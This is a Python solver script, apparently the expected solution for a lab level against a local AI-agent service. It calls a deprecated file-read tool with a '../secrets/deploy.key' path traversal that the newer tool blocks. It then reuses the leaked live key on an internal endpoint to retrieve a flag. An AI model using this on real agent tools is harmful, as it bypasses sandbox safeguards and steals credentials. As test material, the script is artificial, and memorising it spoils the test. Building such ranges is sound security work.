"""l05 预期解法：注册表对比 → 遗留实现越界读取 → 用部署密钥开内部清单。"""
from __future__ import annotations

import json
import re
import urllib.error
import urllib.request


def _req(method: str, url: str, data=None, headers=None, timeout: float = 15.0):
    body = None
    h = {"User-Agent": "range-selftest/1.0"}
    if data is not None:
        body = json.dumps(data).encode()
        h["Content-Type"] = "application/json"
    h.update(headers or {})
    req = urllib.request.Request(url, data=body, method=method, headers=h)
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def _jget(method: str, url: str, data=None, headers=None):
    st, text = _req(method, url, data, headers)
    try:
        return st, json.loads(text)
    except Exception:
        return st, {"_raw": text}


def solve(level, ctx, svcs):
    port = next(s["port"] for s in svcs if s["name"] == "agent")
    base = f"http://127.0.0.1:{port}"

    # CP1 · 读注册表，找出同类能力的另一份实现；用新版读工作区笔记建立基线
    st, reg = _jget("GET", f"{base}/api/tools")
    if st != 200:
        raise RuntimeError(f"工具注册表不可读 {st}")
    names = [t.get("name") for t in reg.get("tools") or []]
    legacy = next((t["name"] for t in reg["tools"]
                   if t.get("deprecated") and str(t.get("name")).startswith("fs.read")), "")
    if not legacy:
        raise RuntimeError(f"注册表里没有遗留的读取实现：{names}")

    st, res = _jget("POST", f"{base}/api/run",
                    {"tool": "fs.read", "args": {"path": "notes.txt"}})
    if st != 200 or not (res.get("result") or {}).get("ok"):
        raise RuntimeError(f"v2 读取基线失败：{res}")

    # v2 应当拦住越界访问（确认沙箱生效，才有对比意义）
    st, blocked = _jget("POST", f"{base}/api/run",
                        {"tool": "fs.read", "args": {"path": "../secrets/deploy.key"}})
    if (blocked.get("result") or {}).get("ok"):
        raise RuntimeError("v2 居然放过了越界路径，靶标行为异常")

    # CP2 · 换遗留实现做同一个动作
    st, leak = _jget("POST", f"{base}/api/run",
                     {"tool": legacy, "args": {"path": "../secrets/deploy.key"}})
    key = ((leak.get("result") or {}).get("content") or "").strip().splitlines()
    key = key[0].strip() if key else ""
    if not key.startswith("sk-live-"):
        raise RuntimeError(f"遗留实现没有读到部署密钥：{json.dumps(leak, ensure_ascii=False)[:200]}")

    # CP3 · 把密钥复用到内部清单接口（走 http.get，落到服务端事件里）
    st, inv = _jget("POST", f"{base}/api/run",
                    {"tool": "http.get",
                     "args": {"url": f"{base}/api/internal/inventory", "api_key": key}})
    body = ((inv.get("result") or {}).get("body") or "")
    m = re.search(r"DSEC\{[a-z0-9]+-[0-9a-f]+\}", body)
    if not m:
        raise RuntimeError(f"内部清单没有返回凭证：{json.dumps(inv, ensure_ascii=False)[:300]}")
    return m.group(0)
